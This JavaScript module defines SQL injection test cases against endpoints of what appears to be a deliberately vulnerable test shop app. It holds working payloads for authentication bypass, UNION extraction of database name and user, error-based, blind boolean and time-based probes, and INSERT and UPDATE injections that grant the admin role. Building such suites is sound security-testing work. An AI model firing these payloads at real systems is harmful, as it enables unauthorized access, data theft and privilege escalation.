const mk = (o) => ({ severity:'High', impact:'SQL injection in normal app endpoint', expectedResult:'Real SQL execution with observable behavior', ...o });
const cases = [];
let n = 1;
const id = () => `APP-${String(n++).padStart(3,'0')}`;
const add = (category, endpoint, tests) => { for (const t of tests) cases.push(mk({ id:id(), category, endpoint, ...t })); };

add('Authentication bypass', '/login', [
  { description:'Normal login', method:'POST', location:'body/json', parameter:'email,password', payload:{email:'admin@shopease.com',password:'admin123'}, severity:'Info', impact:'Baseline' },
  { description:'String-based auth bypass', method:'POST', location:'body/json', parameter:'email', payload:{email:"admin@shopease.com' OR '1'='1' -- ",password:'x'} },
  { description:'Comment auth bypass', method:'POST', location:'body/json', parameter:'email', payload:{email:"admin@shopease.com'#",password:'x'} },
  { description:'Boolean blind auth', method:'POST', location:'body/json', parameter:'email', payload:{email:"admin@shopease.com' AND '1'='1' -- ",password:'x'} },
]);
add('Error-based', '/search', [
  { description:'Normal search', method:'GET', location:'query', parameter:'q', payload:{q:'laptop'}, severity:'Info', impact:'Baseline' },
  { description:'Error-based single quote', method:'GET', location:'query', parameter:'q', payload:{q:"'"} },
  { description:'EXTRACTVALUE error', method:'GET', location:'query', parameter:'q', payload:{q:"x' AND EXTRACTVALUE(1,CONCAT(0x7e,DATABASE()))-- "} },
]);
add('UNION-based', '/search', [
  { description:'UNION column probe', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- "} },
  { description:'UNION extract DB', method:'GET', location:'query', parameter:'q', payload:{q:"x%' UNION SELECT 1,DATABASE(),USER(),4,5,6,7,8,9,10,11,12-- "} },
]);
add('Boolean-based blind', '/search', [
  { description:'Boolean true', method:'GET', location:'query', parameter:'q', payload:{q:"laptop%' AND 1=1-- "} },
  { description:'Boolean false', method:'GET', location:'query', parameter:'q', payload:{q:"laptop%' AND 1=2-- "} },
]);
add('Time-based blind', '/search', [
  { description:'Time true', method:'GET', location:'query', parameter:'q', payload:{q:"laptop%' AND SLEEP(2)-- "} },
  { description:'Time false', method:'GET', location:'query', parameter:'q', payload:{q:"laptop%' AND IF(1=2,SLEEP(2),0)-- "} },
]);
add('LIKE-based', '/search', [
  { description:'LIKE wildcard', method:'GET', location:'query', parameter:'q', payload:{q:"%"}, severity:'Info', impact:'Baseline' },
  { description:'LIKE injection', method:'GET', location:'query', parameter:'q', payload:{q:"test%' OR '1'='1' -- "} },
]);
add('Numeric-based', '/product/:id', [
  { description:'Normal product id', method:'GET', location:'path', parameter:'id', endpoint:'/product/1', rawPath:true, payload:{id:'1'}, severity:'Info', impact:'Baseline' },
  { description:'Numeric OR', method:'GET', location:'path', parameter:'id', endpoint:'/product/1 OR 1=1', rawPath:true, payload:{id:'1 OR 1=1'} },
]);
add('ORDER BY', '/products/sort', [
  { description:'Normal sort', method:'GET', location:'query', parameter:'sort,dir', payload:{sort:'price',dir:'asc'}, severity:'Info', impact:'Baseline' },
  { description:'ORDER BY injection', method:'GET', location:'query', parameter:'sort', payload:{sort:'(CASE WHEN 1=1 THEN price ELSE id END)',dir:'asc'} },
  { description:'ORDER BY error', method:'GET', location:'query', parameter:'sort', payload:{sort:'not_a_column',dir:'asc'} },
]);
add('INSERT-based', '/registration', [
  { description:'Normal registration', method:'POST', location:'body/json', parameter:'email,first_name,last_name,password', payload:{email:`app_${Date.now()}@test.local`,first_name:'A',last_name:'B',password:'Password123!'}, severity:'Info', impact:'Baseline' },
  { description:'INSERT injection', method:'POST', location:'body/json', parameter:'first_name', payload:{email:`inj_${Date.now()}@test.local`,first_name:"x','y','admin',FALSE,TRUE)-- ",last_name:'B',password:'Password123!'} },
]);
add('UPDATE-based', '/profile/update', [
  { description:'Normal profile update', method:'POST', location:'body/json', parameter:'user_id,first_name,last_name,phone', payload:{user_id:1,first_name:'Admin',last_name:'User',phone:'555'}, severity:'Info', impact:'Baseline' },
  { description:'UPDATE injection', method:'POST', location:'body/json', parameter:'phone', payload:{user_id:2,first_name:'Test',last_name:'User',phone:"555', role='admin' WHERE id=2-- "} },
]);
add('Second-order', '/profile/render', [
  { description:'Store second-order payload', method:'POST', location:'body/json', endpoint:'/profile/update', parameter:'first_name', payload:{user_id:3,first_name:"' OR '1'='1",last_name:'S',phone:'1'}, expectedResult:'Stored' },
  { description:'Trigger second-order profile render', method:'GET', location:'query', parameter:'user_id', payload:{user_id:3}, expectedResult:'Stored value reused in later query' },
]);
add('Path parameter', '/category/:name', [
  { description:'Normal category', method:'GET', location:'path', parameter:'name', endpoint:'/category/electronics', rawPath:true, payload:{name:'electronics'}, severity:'Info', impact:'Baseline' },
  { description:'Path injection', method:'GET', location:'path', parameter:'name', endpoint:"/category/electronics' OR '1'='1' -- ", rawPath:true, payload:{name:"electronics' OR '1'='1' -- "} },
]);

module.exports = { cases, categories: [...new Set(cases.map(c=>c.category))] };
